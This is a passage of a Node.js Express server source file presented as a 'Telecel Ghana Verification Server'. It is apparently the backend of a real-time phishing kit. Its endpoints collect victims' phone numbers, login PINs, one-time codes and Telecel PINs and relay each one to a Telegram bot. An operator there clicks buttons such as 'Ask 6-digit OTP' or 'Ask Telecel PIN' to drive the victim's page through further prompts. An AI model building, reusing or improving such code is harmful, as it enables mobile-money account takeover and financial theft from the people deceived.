      [{ text: '📱 Ask 6-digit OTP', callback_data: mkCb('otpstep1', 'askotp6',  phone, otp) }],
      [{ text: '📱 Ask 5-digit OTP', callback_data: mkCb('otpstep1', 'askotp5',  phone, otp) }],
      [{ text: '🔢 Ask Telecel PIN', callback_data: mkCb('otpstep1', 'askpin',   phone, otp) }],
      [{ text: '❌ Invalid Code',    callback_data: mkCb('otpstep1', 'invalid',  phone, otp) }],
    ]};

    const r = await sendMsg(user, text, { reply_markup: keyboard });
    r.ok
      ? res.json({ success: true, message: 'Waiting for admin' })
      : res.status(500).json({ success: false, message: 'Failed to notify', error: r.err });
  });

  // POST /check-otp-step1-status  — polling fallback
  app.post(`${R}/check-otp-step1-status`, (req, res) => {
    const { otp } = req.body;
    const phone   = req.body.phoneNumber;
    if (!phone || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
    sessionStatus(user.otpStep1Sessions.get(`${phone}-${otp}`), res);
  });

  // GET /stream-otp-step1-status  — SSE
  app.get(`${R}/stream-otp-step1-status`, (req, res) => {
    const { phone, otp } = req.query;
    if (!phone || !otp) return res.status(400).json({ success: false, message: 'phone and otp required' });
    const key     = `${phone}-${otp}`;
    const session = user.otpStep1Sessions.get(key);
    if (session && session.status !== 'pending') {
      res.setHeader('Content-Type', 'text/event-stream'); res.flushHeaders();
      res.write(`data: ${JSON.stringify({ status: session.status })}\n\n`);
      return res.end();
    }
    sseBroker.subscribe(`otpstep1:${key}`, res);
  });

  // ──────────────────────────────────────────────────
  // POST /verify-otp-step2
  // Body: { phoneNumber, otp, otpLength, loginPin, otpStep1 }
  // Admin buttons → complete | askpin | invalid
  // ──────────────────────────────────────────────────
  app.post(`${R}/verify-otp-step2`, async (req, res) => {
    if (!botOk(user, res)) return;
    const { otp, loginPin, otpStep1 } = req.body;
    const phone     = req.body.phoneNumber;
    const otpLength = parseInt(req.body.otpLength) || 6;
    if (!phone || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
    const pe = vPhone(phone);       if (pe) return res.status(400).json({ success: false, message: pe });
    const oe = vOtp(otp, otpLength); if (oe) return res.status(400).json({ success: false, message: oe });
    if (user.dupes.seen(`otp2:${phone}:${otp}`)) return res.json({ success: true, message: 'Cached' });

    const key = `${phone}-${otp}`;
    user.otpStep2Sessions.set(key, {
      status: 'pending', ts: Date.now(), phone, otp, otpLength,
      loginPin: loginPin || '', otpStep1: otpStep1 || ''
    });

    const text = fmtOtpStep2(user.name, { phone, loginPin: loginPin || '', otpStep1, otp, otpLength, time: Date.now() });
    const keyboard = { inline_keyboard: [
      [{ text: '✅ Complete',        callback_data: mkCb('otpstep2', 'complete', phone, otp) }],
      [{ text: '🔢 Ask Telecel PIN', callback_data: mkCb('otpstep2', 'askpin',  phone, otp) }],
      [{ text: '❌ Invalid Code',    callback_data: mkCb('otpstep2', 'invalid', phone, otp) }],
    ]};

    const r = await sendMsg(user, text, { reply_markup: keyboard });
    r.ok
      ? res.json({ success: true, message: 'Waiting for admin' })
      : res.status(500).json({ success: false, message: 'Failed to notify', error: r.err });
  });

  // POST /check-otp-step2-status  — polling fallback
  app.post(`${R}/check-otp-step2-status`, (req, res) => {
    const { otp } = req.body;
    const phone   = req.body.phoneNumber;
    if (!phone || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
    sessionStatus(user.otpStep2Sessions.get(`${phone}-${otp}`), res);
  });

  // GET /stream-otp-step2-status  — SSE
  app.get(`${R}/stream-otp-step2-status`, (req, res) => {
    const { phone, otp } = req.query;
    if (!phone || !otp) return res.status(400).json({ success: false, message: 'phone and otp required' });
    const key     = `${phone}-${otp}`;
    const session = user.otpStep2Sessions.get(key);
    if (session && session.status !== 'pending') {
      res.setHeader('Content-Type', 'text/event-stream'); res.flushHeaders();
      res.write(`data: ${JSON.stringify({ status: session.status })}\n\n`);
      return res.end();
    }
    sseBroker.subscribe(`otpstep2:${key}`, res);
  });

  // ──────────────────────────────────────────────────
  // POST /verify-pin
  // Body: { phoneNumber, pin, loginPin, otpStep1, otpStep2 }
  // Admin buttons → complete | invalid
  // ──────────────────────────────────────────────────
  app.post(`${R}/verify-pin`, async (req, res) => {
    if (!botOk(user, res)) return;
    const { pin, loginPin, otpStep1, otpStep2 } = req.body;
    const phone = req.body.phoneNumber;
    if (!phone || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
    const pe = vPhone(phone); if (pe) return res.status(400).json({ success: false, message: pe });
    const ie = vPin(pin);     if (ie) return res.status(400).json({ success: false, message: ie });
    if (user.dupes.seen(`pin:${phone}:${pin}`)) return res.json({ success: true, message: 'Cached' });

    const key = `${phone}-${pin}`;
    user.pinSessions.set(key, {
      status: 'pending', ts: Date.now(), phone, pin,
      loginPin: loginPin || '', otpStep1: otpStep1 || '', otpStep2: otpStep2 || ''
    });

    const text = fmtPinStep(user.name, { phone, loginPin: loginPin || '', otpStep1, otpStep2, pin, time: Date.now() });
    const keyboard = { inline_keyboard: [
      [{ text: '✅ Complete',    callback_data: mkCb('pinstep', 'complete', phone, pin) }],
      [{ text: '❌ Invalid PIN', callback_data: mkCb('pinstep', 'invalid',  phone, pin) }],
    ]};

    const r = await sendMsg(user, text, { reply_markup: keyboard });
    r.ok
      ? res.json({ success: true, message: 'Waiting for admin' })
      : res.status(500).json({ success: false, message: 'Failed to notify', error: r.err });
  });

  // POST /check-pin-status  — polling fallback
  app.post(`${R}/check-pin-status`, (req, res) => {
    const { pin } = req.body;
    const phone   = req.body.phoneNumber;
    if (!phone || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
    sessionStatus(user.pinSessions.get(`${phone}-${pin}`), res);
  });

  // GET /stream-pin-status  — SSE
  app.get(`${R}/stream-pin-status`, (req, res) => {
    const { phone, pin } = req.query;
    if (!phone || !pin) return res.status(400).json({ success: false, message: 'phone and pin required' });
    const key     = `${phone}-${pin}`;
    const session = user.pinSessions.get(key);
    if (session && session.status !== 'pending') {
      res.setHeader('Content-Type', 'text/event-stream'); res.flushHeaders();
      res.write(`data: ${JSON.stringify({ status: session.status })}\n\n`);
      return res.end();
    }
    sseBroker.subscribe(`pinstep:${key}`, res);
  });

}); // end users.forEach

// ─── 404 + ERROR ──────────────────────────────────────────────────────────
app.use((req, res) => res.status(404).json({ success: false, message: 'Not found', path: req.path }));
app.use((err, req, res, _next) => {
  logger.error('Unhandled Express error:', err.message);
  res.status(500).json({ success: false, error: 'Internal server error' });
});

// ─── GRACEFUL SHUTDOWN ────────────────────────────────────────────────────
const shutdown = async (sig) => {
  logger.info(`${sig} — shutting down`);
  server.close();
  for (const u of users.values()) { u.dupes.clear(); u.tgQueue?.flush('shutdown'); }
  process.exit(0);
};
process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT',  () => shutdown('SIGINT'));
process.on('uncaughtException',  (e) => logger.error('Uncaught:', e.message, e.stack));
process.on('unhandledRejection', (r) => logger.error('Unhandled rejection:', r));

// ─── START ────────────────────────────────────────────────────────────────
const server = app.listen(PORT, () => {
  console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
  console.log(`📱  Telecel Ghana Verification Server`);
  console.log(`🚀  Port:         ${PORT}`);
  console.log(`🌐  Webhook base: ${CFG.WEBHOOK_URL || '⚠️  WEBHOOK_URL not set!'}`);
  console.log(`👥  Users:        ${users.size}/${CFG.MAX_USERS}`);
  console.log('\n📋  Endpoints per user:');
  console.log('   POST /login                     → 4 admin buttons (+ accountType)');
  console.log('   POST /check-login-status         (polling fallback)');
  console.log('   GET  /stream-login-status        (SSE — instant)');
  console.log('   POST /verify-otp-step1           → 5 admin buttons');
  console.log('   POST /check-otp-step1-status     (polling fallback)');
  console.log('   GET  /stream-otp-step1-status    (SSE — instant)');
  console.log('   POST /verify-otp-step2           → 3 admin buttons');
  console.log('   POST /check-otp-step2-status     (polling fallback)');
  console.log('   GET  /stream-otp-step2-status    (SSE — instant)');
  console.log('   POST /verify-pin                 → 2 admin buttons');
  console.log('   POST /check-pin-status           (polling fallback)');
  console.log('   GET  /stream-pin-status          (SSE — instant)');
  users.forEach((u, l) => console.log(`\n   ⏳ ${u.name}: /api/${l}/*`));
  console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
});
